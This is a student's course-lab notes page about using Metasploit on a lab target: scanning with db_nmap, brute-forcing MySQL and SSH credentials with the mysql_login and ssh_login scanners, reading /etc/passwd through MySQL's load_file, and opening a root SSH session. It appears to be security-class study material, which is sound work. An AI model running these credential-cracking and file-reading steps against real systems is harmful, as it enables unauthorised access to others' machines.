[Next: Metasploit Lab -- Samba](https://github.com/sambeaudet/Tech-Journal/wiki/SEC-335---Lab-6-2:-Metasploit-Class-Lab---SAMBA)

[Back: Intro to Metasploit](https://github.com/sambeaudet/Tech-Journal/wiki/SEC335---Assignment-5-1:-Intro-to-Metasploit)

[back](https://github.com/sambeaudet/Tech-Journal/wiki/SEC335-F19)

***

[Lab Guide](https://docs.google.com/document/d/1I3AA9RbxkLBIXCpiOkaU1h2Uvw7B2ouaVdm3tHZruIo/edit?usp=sharing)

***

**Requirements**
* Kali Linux
* Target 1

Initialize Metasploit
open msfconsole
configure to use that workspace
Database nmap scan
* db_nmap (target IP)

Show scanned ports
* services

Modules
* search (module keyword)
* info/options
* set (variable_name) (setting)
* unset (variable_name)

**Explore MySQL**

Mysql_login auxiliary scanner
* use scanner/mysql/mysql_login
* edit variables/settings and exploit
* * this should uncover the root password for MySQL.

On another Kali Terminal
* mysql -u root -p [cracked password] -h [ip of targ1]
* use the load_file function to access /etc/passwd

                         **

SSH_login auxiliary scanner
* use auxiliary/scanner/ssh/ssh_login
* * cracks ssh username/passwords against a target
* exploit to obtain a password and open SSH session
* use 'sessions' to access Target1
* run whoami, id, uname-a to show root access

***

[back](https://github.com/sambeaudet/Tech-Journal/wiki/SEC335-F19)